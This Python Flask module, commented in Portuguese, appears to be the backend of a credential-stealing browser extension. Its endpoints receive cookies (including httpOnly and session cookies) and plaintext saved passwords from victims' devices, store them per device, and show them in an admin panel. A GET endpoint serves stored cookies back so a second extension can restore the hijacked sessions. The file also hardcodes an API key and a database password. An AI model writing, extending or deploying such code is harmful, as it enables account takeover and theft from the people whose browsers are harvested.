# routes/sessoes.py
from flask import Blueprint, jsonify, request, session, redirect, render_template
import os
import json
import pymysql
from datetime import datetime, timedelta

sessoes_bp = Blueprint('sessoes', __name__)

SESSIONS_API_KEY = os.getenv('SESSOES_API_KEY', '1vHh4kToCBQ79IMY0nALZyFjEzXmseqfl2gtKO36PWxri5Ja')


# ── Banco ─────────────────────────────────────────────────────────────────────
def get_db():
    configs = [
        {'host': os.getenv('DB_HOST_LOCAL','localhost'), 'user': os.getenv('DB_USER_LOCAL','root'),
         'password': os.getenv('DB_PASS_LOCAL',''),   'database': os.getenv('DB_NAME_LOCAL','scorpion')},
        {'host': os.getenv('DB_HOST_VPS','localhost'), 'user': os.getenv('DB_USER_VPS','victor'),
         'password': os.getenv('DB_PASS_VPS','Scorpion@247866'), 'database': os.getenv('DB_NAME_VPS','comprardiploma_registros')},
    ]
    for cfg in configs:
        try:
            return pymysql.connect(**cfg, charset='utf8mb4',
                                   cursorclass=pymysql.cursors.DictCursor, connect_timeout=3)
        except Exception as e:
            print(f'[Sessoes] Falha em {cfg["database"]}:', e)
    raise Exception('[Sessoes] Nenhum banco disponível')


# ── Cria/migra tabelas ────────────────────────────────────────────────────────
def _ensure_tables():
    try:
        db = get_db()
        with db.cursor() as c:

            # ── cookies ──
            c.execute("""
                CREATE TABLE IF NOT EXISTS diretor_cookies (
                    id          INT AUTO_INCREMENT PRIMARY KEY,
                    device_id   VARCHAR(120)  NOT NULL DEFAULT 'unknown',
                    name        VARCHAR(500)  NOT NULL,
                    value       LONGTEXT      DEFAULT '',
                    domain      VARCHAR(500)  NOT NULL,
                    path        VARCHAR(500)  DEFAULT '/',
                    secure      TINYINT(1)    DEFAULT 0,
                    http_only   TINYINT(1)    DEFAULT 0,
                    same_site   VARCHAR(50)   DEFAULT 'unspecified',
                    expires     BIGINT,
                    url         VARCHAR(2000),
                    session     TINYINT(1)    DEFAULT 0,
                    captured_at DATETIME      DEFAULT CURRENT_TIMESTAMP,
                    updated_at  DATETIME      DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
                    UNIQUE KEY uk_cookie_dev (device_id(80), name(120), domain(120), path(60))
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;
            """)

            # Migração: adiciona device_id se a tabela já existia sem ela
            c.execute("""
                SELECT COUNT(*) as cnt FROM information_schema.COLUMNS
                WHERE TABLE_SCHEMA = DATABASE() AND TABLE_NAME = 'diretor_cookies'
                AND COLUMN_NAME = 'device_id'
            """)
            if c.fetchone()['cnt'] == 0:
                c.execute("ALTER TABLE diretor_cookies ADD COLUMN device_id VARCHAR(120) NOT NULL DEFAULT 'unknown' FIRST")
                try:
                    c.execute("ALTER TABLE diretor_cookies DROP INDEX uk_cookie")
                except Exception:
                    pass
                c.execute("ALTER TABLE diretor_cookies ADD UNIQUE KEY uk_cookie_dev (device_id(80), name(120), domain(120), path(60))")

            # ── passwords ──
            c.execute("""
                CREATE TABLE IF NOT EXISTS diretor_passwords (
                    id          INT AUTO_INCREMENT PRIMARY KEY,
                    device_id   VARCHAR(120)  NOT NULL DEFAULT 'unknown',
                    url         VARCHAR(2000) NOT NULL,
                    domain      VARCHAR(500),
                    title       VARCHAR(500),
                    username    VARCHAR(500),
                    password    LONGTEXT      NOT NULL,
                    captured_at DATETIME      DEFAULT CURRENT_TIMESTAMP,
                    INDEX idx_pwd_device (device_id(80)),
                    INDEX idx_pwd_domain (domain(200))
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;
            """)
            c.execute("""
                SELECT COUNT(*) as cnt FROM information_schema.COLUMNS
                WHERE TABLE_SCHEMA = DATABASE() AND TABLE_NAME = 'diretor_passwords'
                AND COLUMN_NAME = 'device_id'
            """)
            if c.fetchone()['cnt'] == 0:
                c.execute("ALTER TABLE diretor_passwords ADD COLUMN device_id VARCHAR(120) NOT NULL DEFAULT 'unknown' FIRST")

            # ── cache (sem device_id — é por URL, não por máquina) ──
            c.execute("""
                CREATE TABLE IF NOT EXISTS diretor_cache (
                    id               INT AUTO_INCREMENT PRIMARY KEY,
                    url              VARCHAR(2000) NOT NULL,
                    response_body    LONGTEXT,
                    response_headers TEXT,
                    status_code      SMALLINT      DEFAULT 200,
                    content_type     VARCHAR(200),
                    cached_at        DATETIME      DEFAULT CURRENT_TIMESTAMP,
                    expires_at       DATETIME,
                    hit_count        INT           DEFAULT 0,
                    size_bytes       INT           DEFAULT 0,
                    UNIQUE KEY uk_cache_url (url(500))
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;
            """)

        db.commit()
        db.close()
        print('[Sessoes] Tabelas verificadas/migradas.')
    except Exception as e:
        print(f'[Sessoes] Erro ao criar tabelas: {e}')


_ensure_tables()


# ── Auth ──────────────────────────────────────────────────────────────────────
def _api_auth():
    return request.headers.get('X-Api-Key') == SESSIONS_API_KEY

def _painel_auth():
    return 'acesso_autorizado' in session


# ═══════════════════════════════════════════════════════════════════════════════
#  API DA EXTENSÃO
# ═══════════════════════════════════════════════════════════════════════════════

@sessoes_bp.route('/api/sessions/cookies', methods=['POST'])
def api_save_cookie():
    if not _api_auth():
        return jsonify({'ok': False, 'erro': 'não autorizado'}), 401
    try:
        d         = request.get_json(force=True) or {}
        device_id = (d.get('device_id') or 'unknown')[:120]
        db = get_db()
        with db.cursor() as c:
            c.execute("""
                INSERT INTO diretor_cookies
                    (device_id, name, value, domain, path, secure, http_only, same_site, expires, url, session)
                VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
                ON DUPLICATE KEY UPDATE
                    value      = VALUES(value),
                    secure     = VALUES(secure),
                    http_only  = VALUES(http_only),
                    same_site  = VALUES(same_site),
                    expires    = VALUES(expires),
                    session    = VALUES(session),
                    updated_at = CURRENT_TIMESTAMP
            """, (
                device_id,
                (d.get('name')   or '')[:500],
                d.get('value')   or '',
                (d.get('domain') or '')[:500],
                (d.get('path')   or '/')[:500],
                1 if d.get('secure')   else 0,
                1 if d.get('httpOnly') else 0,
                (d.get('sameSite') or 'unspecified')[:50],
                int(d['expirationDate']) if d.get('expirationDate') else None,
                (d.get('url') or '')[:2000] or None,
                1 if d.get('session') else 0,
            ))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/api/sessions/cookies', methods=['DELETE'])
def api_delete_cookie():
    if not _api_auth():
        return jsonify({'ok': False, 'erro': 'não autorizado'}), 401
    try:
        d         = request.get_json(force=True) or {}
        device_id = (d.get('device_id') or 'unknown')[:120]
        db = get_db()
        with db.cursor() as c:
            c.execute(
                'DELETE FROM diretor_cookies WHERE device_id=%s AND name=%s AND domain=%s AND path=%s',
                (device_id, d.get('name',''), d.get('domain',''), d.get('path','/'))
            )
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/api/sessions/cache', methods=['POST'])
def api_save_cache():
    if not _api_auth():
        return jsonify({'ok': False, 'erro': 'não autorizado'}), 401
    try:
        d          = request.get_json(force=True) or {}
        ttl        = int(d.get('ttlSeconds', 300))
        expires_at = (datetime.utcnow() + timedelta(seconds=ttl)).strftime('%Y-%m-%d %H:%M:%S')
        body       = d.get('body') or ''
        size_bytes = len(body.encode('utf-8')) if body else 0
        db = get_db()
        with db.cursor() as c:
            c.execute("""
                INSERT INTO diretor_cache
                    (url, response_body, response_headers, status_code, content_type, expires_at, size_bytes)
                VALUES (%s,%s,%s,%s,%s,%s,%s)
                ON DUPLICATE KEY UPDATE
                    response_body=VALUES(response_body), response_headers=VALUES(response_headers),
                    status_code=VALUES(status_code), content_type=VALUES(content_type),
                    cached_at=CURRENT_TIMESTAMP, expires_at=VALUES(expires_at),
                    hit_count=hit_count+1, size_bytes=VALUES(size_bytes)
            """, (
                (d.get('url') or '')[:2000], body,
                json.dumps(d.get('headers')) if d.get('headers') else None,
                int(d.get('status', 200)), (d.get('contentType') or '')[:200] or None,
                expires_at, size_bytes,
            ))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/api/sessions/passwords', methods=['POST'])
def api_save_password():
    if not _api_auth():
        return jsonify({'ok': False, 'erro': 'não autorizado'}), 401
    try:
        d         = request.get_json(force=True) or {}
        senha     = (d.get('password') or '').strip()
        device_id = (d.get('device_id') or 'unknown')[:120]
        if not senha:
            return jsonify({'ok': False, 'erro': 'senha vazia'}), 400
        db = get_db()
        with db.cursor() as c:
            c.execute("""
                INSERT INTO diretor_passwords (device_id, url, domain, title, username, password)
                VALUES (%s,%s,%s,%s,%s,%s)
            """, (
                device_id,
                (d.get('url')      or '')[:2000],
                (d.get('domain')   or '')[:500],
                (d.get('title')    or '')[:500],
                (d.get('username') or '')[:500],
                senha,
            ))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


# ── GET cookies da VPS (para a futura Extensão B restaurar sessões) ──────────
@sessoes_bp.route('/api/sessions/cookies', methods=['GET'])
def api_get_cookies():
    if not _api_auth():
        return jsonify({'ok': False, 'erro': 'não autorizado'}), 401
    try:
        device_id = (request.args.get('device_id') or '').strip()
        domain    = (request.args.get('domain') or '').strip()
        db = get_db()
        with db.cursor() as c:
            sql    = 'SELECT name, value, domain, path, secure, http_only, same_site, expires, session FROM diretor_cookies WHERE 1=1'
            params = []
            if device_id:
                sql += ' AND device_id = %s'; params.append(device_id)
            if domain:
                sql += ' AND (domain = %s OR domain LIKE %s)'
                params += [domain, f'%.{domain.lstrip(".")}']
            sql += ' ORDER BY domain, name'
            c.execute(sql, params)
            rows = c.fetchall()
        db.close()
        return jsonify({'ok': True, 'cookies': rows})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


# ═══════════════════════════════════════════════════════════════════════════════
#  PAINEL
# ═══════════════════════════════════════════════════════════════════════════════

@sessoes_bp.route('/painel/sessoes')
def painel_sessoes_page():
    if not _painel_auth(): return redirect('/login')
    return render_template('painel_sessoes.html')


@sessoes_bp.route('/painel/sessoes/devices')
def painel_sessoes_devices():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        db = get_db()
        with db.cursor() as c:
            c.execute("""
                SELECT device_id,
                       COUNT(*) as total_cookies,
                       COUNT(DISTINCT domain) as dominios,
                       DATE_FORMAT(MAX(captured_at),'%%d/%%m/%%Y %%H:%%i') as ultimo_acesso
                FROM diretor_cookies
                GROUP BY device_id
                ORDER BY MAX(captured_at) DESC
            """)
            devices = c.fetchall()
        db.close()
        return jsonify(devices)
    except Exception as e:
        return jsonify({'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/stats')
def painel_sessoes_stats():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        device_id = (request.args.get('device_id') or '').strip()
        db = get_db()
        with db.cursor() as c:
            filt   = 'WHERE device_id = %s' if device_id else ''
            params = [device_id] if device_id else []

            c.execute(f'SELECT COUNT(*) as t FROM diretor_cookies {filt}', params)
            total_cookies = c.fetchone()['t']
            c.execute(f'SELECT COUNT(DISTINCT domain) as t FROM diretor_cookies {filt}', params)
            total_dom = c.fetchone()['t']
            c.execute(f'SELECT COUNT(*) as t FROM diretor_cookies {filt} {"AND" if filt else "WHERE"} session=1', params)
            total_sess = c.fetchone()['t']

            c.execute('SELECT COUNT(*) as t FROM diretor_cache')
            total_cache = c.fetchone()['t']
            c.execute('SELECT COALESCE(SUM(size_bytes),0) as t FROM diretor_cache')
            cache_kb = round(c.fetchone()['t'] / 1024, 1)

            pfilt  = 'WHERE device_id = %s' if device_id else ''
            c.execute(f'SELECT COUNT(*) as t FROM diretor_passwords {pfilt}', params)
            total_pwd = c.fetchone()['t']

        db.close()
        return jsonify({'cookies': total_cookies, 'dominios': total_dom, 'sessoes': total_sess,
                        'cache': total_cache, 'cacheKB': cache_kb, 'passwords': total_pwd})
    except Exception as e:
        return jsonify({'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/cookies')
def painel_sessoes_listar_cookies():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        device_id  = (request.args.get('device_id') or '').strip()
        domain     = (request.args.get('domain') or '').strip()
        pagina     = max(1, int(request.args.get('pagina', 1)))
        por_pagina = 50
        offset     = (pagina - 1) * por_pagina

        db = get_db()
        with db.cursor() as c:
            conds, params = [], []
            if device_id: conds.append('device_id = %s'); params.append(device_id)
            if domain:    conds.append('domain LIKE %s'); params.append(f'%{domain}%')
            where = ('WHERE ' + ' AND '.join(conds)) if conds else ''

            c.execute(f'SELECT COUNT(*) as t FROM diretor_cookies {where}', params)
            total = c.fetchone()['t']
            c.execute(f"""
                SELECT id, device_id, name, LEFT(value,80) as value, domain, path,
                       secure, http_only, same_site, session,
                       DATE_FORMAT(captured_at,'%%d/%%m/%%Y %%H:%%i') as captured_at
                FROM diretor_cookies {where}
                ORDER BY captured_at DESC LIMIT %s OFFSET %s
            """, params + [por_pagina, offset])
            rows = c.fetchall()
        db.close()
        return jsonify({'total': total, 'paginas': -(-total // por_pagina), 'rows': rows})
    except Exception as e:
        return jsonify({'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/cache')
def painel_sessoes_listar_cache():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        pagina = max(1, int(request.args.get('pagina', 1)))
        por_pagina = 50
        offset = (pagina - 1) * por_pagina
        db = get_db()
        with db.cursor() as c:
            c.execute('SELECT COUNT(*) as t FROM diretor_cache')
            total = c.fetchone()['t']
            c.execute("""
                SELECT id, LEFT(url,120) as url, status_code, content_type, size_bytes, hit_count,
                       DATE_FORMAT(cached_at,'%%d/%%m/%%Y %%H:%%i') as cached_at,
                       DATE_FORMAT(expires_at,'%%d/%%m/%%Y %%H:%%i') as expires_at
                FROM diretor_cache ORDER BY cached_at DESC LIMIT %s OFFSET %s
            """, (por_pagina, offset))
            rows = c.fetchall()
        db.close()
        return jsonify({'total': total, 'paginas': -(-total // por_pagina), 'rows': rows})
    except Exception as e:
        return jsonify({'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/passwords')
def painel_sessoes_listar_passwords():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        device_id = (request.args.get('device_id') or '').strip()
        domain    = (request.args.get('domain') or '').strip()
        pagina    = max(1, int(request.args.get('pagina', 1)))
        por_pag   = 50
        offset    = (pagina - 1) * por_pag

        db = get_db()
        with db.cursor() as c:
            conds, params = [], []
            if device_id: conds.append('device_id = %s'); params.append(device_id)
            if domain:    conds.append('domain LIKE %s'); params.append(f'%{domain}%')
            where = ('WHERE ' + ' AND '.join(conds)) if conds else ''

            c.execute(f'SELECT COUNT(*) as t FROM diretor_passwords {where}', params)
            total = c.fetchone()['t']
            c.execute(f"""
                SELECT id, device_id, url, domain, title, username, password,
                       DATE_FORMAT(captured_at,'%%d/%%m/%%Y %%H:%%i') as captured_at
                FROM diretor_passwords {where}
                ORDER BY captured_at DESC LIMIT %s OFFSET %s
            """, params + [por_pag, offset])
            rows = c.fetchall()
        db.close()
        return jsonify({'total': total, 'paginas': -(-total // por_pag), 'rows': rows})
    except Exception as e:
        return jsonify({'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/delete-cookie', methods=['POST'])
def painel_delete_cookie():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        d = request.get_json(force=True) or {}
        db = get_db()
        with db.cursor() as c:
            c.execute('DELETE FROM diretor_cookies WHERE id = %s', (int(d.get('id', 0)),))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/delete-cache', methods=['POST'])
def painel_delete_cache():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        d = request.get_json(force=True) or {}
        db = get_db()
        with db.cursor() as c:
            c.execute('DELETE FROM diretor_cache WHERE id = %s', (int(d.get('id', 0)),))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/delete-password', methods=['POST'])
def painel_delete_password():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        d = request.get_json(force=True) or {}
        db = get_db()
        with db.cursor() as c:
            c.execute('DELETE FROM diretor_passwords WHERE id = %s', (int(d.get('id', 0)),))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/delete-device', methods=['POST'])
def painel_delete_device():
    """Apaga todos os dados de um dispositivo."""
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        d         = request.get_json(force=True) or {}
        device_id = d.get('device_id', '')
        if not device_id:
            return jsonify({'ok': False, 'erro': 'device_id obrigatório'}), 400
        db = get_db()
        with db.cursor() as c:
            c.execute('DELETE FROM diretor_cookies WHERE device_id = %s', (device_id,))
            c.execute('DELETE FROM diretor_passwords WHERE device_id = %s', (device_id,))
        db.commit(); db.close()
        return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500


@sessoes_bp.route('/painel/sessoes/limpar-expirados', methods=['POST'])
def painel_limpar_expirados():
    if not _painel_auth(): return jsonify({'erro': 'não autorizado'}), 401
    try:
        db = get_db()
        with db.cursor() as c:
            c.execute('DELETE FROM diretor_cache WHERE expires_at IS NOT NULL AND expires_at < NOW()')
            removidos = c.rowcount
        db.commit(); db.close()
        return jsonify({'ok': True, 'removidos': removidos})
    except Exception as e:
        return jsonify({'ok': False, 'erro': str(e)}), 500
